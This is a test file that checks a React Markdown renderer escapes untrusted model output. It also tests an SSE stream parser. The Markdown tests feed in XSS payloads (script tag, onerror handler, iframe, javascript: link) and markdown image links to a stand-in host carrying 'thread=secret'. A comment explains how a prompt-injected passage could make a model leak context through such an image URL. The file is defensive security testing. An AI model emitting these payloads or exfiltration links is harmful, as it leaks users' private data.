/**
 * Markdown safety and stream parsing — the two places the browser can be hurt by input.
 *
 * Streamlit escaped HTML for free; React does not. The text rendered here is model output,
 * and the model's context holds retrieved documents and the user's own words — both treated
 * as data rather than instructions everywhere else in this codebase. Rendering it as trusted
 * HTML would undo that at the last step, which is why `html: false` is a security setting
 * with a test rather than a configuration line with a comment.
 */
import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { Markdown, MarkdownInline } from "../components/Markdown";

describe("markdown never renders raw HTML from model output", () => {
  it("escapes a script tag instead of executing it", () => {
    const { container } = render(<Markdown text={'<script>window.x=1</script>'} />);
    expect(container.querySelector("script")).toBeNull();
    expect(container.textContent).toContain("<script>");
  });

  it("escapes an image error handler", () => {
    const { container } = render(<Markdown text={'<img src=x onerror="alert(1)">'} />);
    // The assertion is about ELEMENTS and ATTRIBUTES, not substrings. Escaping renders the
    // literal text `onerror` as inert content, so `innerHTML` legitimately contains that
    // word — asserting on the string fails against safe output, which is the wrong direction
    // for a security test to fail in.
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelectorAll("*")).toSatisfy((nodes: NodeListOf<Element>) =>
      Array.from(nodes).every((el) => !el.hasAttribute("onerror")),
    );
    expect(container.textContent).toContain("onerror"); // present, but as text
  });

  it("escapes an iframe", () => {
    const { container } = render(<Markdown text={'<iframe src="https://evil.example"></iframe>'} />);
    expect(container.querySelector("iframe")).toBeNull();
  });

  it("refuses a javascript: link", () => {
    // markdown-it's default `validateLink` rejects these; the assertion pins that we have
    // not overridden it.
    const { container } = render(<Markdown text={"[click](javascript:alert(1))"} />);
    const href = container.querySelector("a")?.getAttribute("href") ?? "";
    expect(href.toLowerCase()).not.toContain("javascript:");
  });

  it("does not fetch a markdown image", () => {
    // `html: false` escapes a RAW <img> tag, but markdown has its own image syntax and that
    // one worked — the request fires automatically, with no interaction. An injected passage
    // could induce the model to put context in the URL, and even a benign image leaks a
    // request to a third party from a page about someone's finances.
    const { container } = render(
      <Markdown text={"![x](https://evil.example/pixel?thread=secret)"} />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelectorAll("[src]")).toHaveLength(0);
    expect(container.textContent).toContain("evil.example"); // shown, not fetched
  });

  it("does not fetch a markdown image from an inline caption either", () => {
    const { container } = render(
      <MarkdownInline text={"**candidates:** ![p](https://evil.example/x.png)"} />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelectorAll("[src]")).toHaveLength(0);
  });

  it("blocks a reference-style image too", () => {
    const { container } = render(
      <Markdown text={"![x][ref]\n\n[ref]: https://evil.example/p.png"} />,
    );
    expect(container.querySelector("img")).toBeNull();
  });

  it("still renders ordinary markdown", () => {
    const { container } = render(<Markdown text={"**bold** and `code`"} />);
    expect(container.querySelector("strong")).toHaveTextContent("bold");
    expect(container.querySelector("code")).toHaveTextContent("code");
  });

  it("renders the ungrounded-ticker alert's emphasis without opening a hole", () => {
    // The server writes this alert with `**TICKER**` emphasis, so the inline renderer has to
    // handle markdown — which is exactly the path an injected tag would travel.
    const { container } = render(
      <MarkdownInline text={'⚠️ mentions **FAKE.DE** <b>x</b>'} />,
    );
    expect(container.querySelector("strong")).toHaveTextContent("FAKE.DE");
    expect(container.querySelector("b")).toBeNull();
  });
});

describe("the stream parser", () => {
  // `sse-starlette` terminates frames with CRLF — verified against the wire with `od -c`.
  // The first version of these tests used "\n\n" because that is what I assumed, so they
  // passed while the parser matched no frame at all and every turn reported a dropped
  // connection. Fixtures now use the REAL separator; the `\n`-only cases are kept because a
  // different SSE server may use them.
  const CRLF = "\r\n";
  /** Feed a body in arbitrary chunks, as a real network would. */
  async function collect(chunks: string[]) {
    const { streamTurn } = await import("../api/client");
    const encoder = new TextEncoder();
    globalThis.fetch = (async () =>
      new Response(
        new ReadableStream({
          start(controller) {
            for (const c of chunks) controller.enqueue(encoder.encode(c));
            controller.close();
          },
        }),
        { status: 200 },
      )) as typeof fetch;
    const out = [];
    for await (const event of streamTurn("t", "hi")) out.push(event);
    return out;
  }

  it("reads events split across chunk boundaries", async () => {
    // A chunk boundary lands mid-JSON on exactly the largest payload — the one carrying the
    // whole view. Parsing before the frame is complete is how a reader mangles it.
    const frame = `event: done${CRLF}data: {"type":"done","answer":"hi","view":{"alerts":[],"cards":[],"cost":null,"sources":[],"schema_version":"1"}}${CRLF}${CRLF}`;
    const events = await collect([frame.slice(0, 30), frame.slice(30, 61), frame.slice(61)]);
    expect(events).toHaveLength(1);
    expect(events[0]!.type).toBe("done");
  });

  it("reads several frames delivered in one chunk", async () => {
    const events = await collect([
      `data: {"type":"step","phase":"call","tool":"x","text":"a"}${CRLF}${CRLF}` +
        `data: {"type":"step","phase":"result","tool":"x","text":"b"}${CRLF}${CRLF}`,
    ]);
    expect(events.map((e) => e.type)).toEqual(["step", "step"]);
  });

  it("ignores comment and event lines, keeping only data", async () => {
    const events = await collect([
      `: keep-alive${CRLF}event: step${CRLF}data: {"type":"step","phase":"call","tool":"x","text":"a"}${CRLF}${CRLF}`,
    ]);
    expect(events).toHaveLength(1);
  });

  it("yields nothing for an empty body rather than hanging", async () => {
    expect(await collect([])).toEqual([]);
  });

  it("still reads LF-only frames, in case the server ever changes", async () => {
    const events = await collect([
      'data: {"type":"step","phase":"call","tool":"x","text":"a"}\n\n',
    ]);
    expect(events).toHaveLength(1);
  });

  it("recovers a CR split across the chunk boundary from its LF", async () => {
    // Only the accumulated buffer ever sees the pair, which is why normalisation happens
    // there rather than per chunk.
    const events = await collect([
      'data: {"type":"step","phase":"call","tool":"x","text":"a"}\r',
      '\n\r\n',
    ]);
    expect(events).toHaveLength(1);
  });

  it("flushes a final frame that has no trailing blank line", async () => {
    // A server omitting the terminator would otherwise leave the terminal `done` unparsed in
    // the buffer, and the caller would report a dropped connection on a completed turn.
    const events = await collect([
      `data: {"type":"error","message":"boom","retryable":true}`,
    ]);
    expect(events).toHaveLength(1);
    expect(events[0]!.type).toBe("error");
  });
});
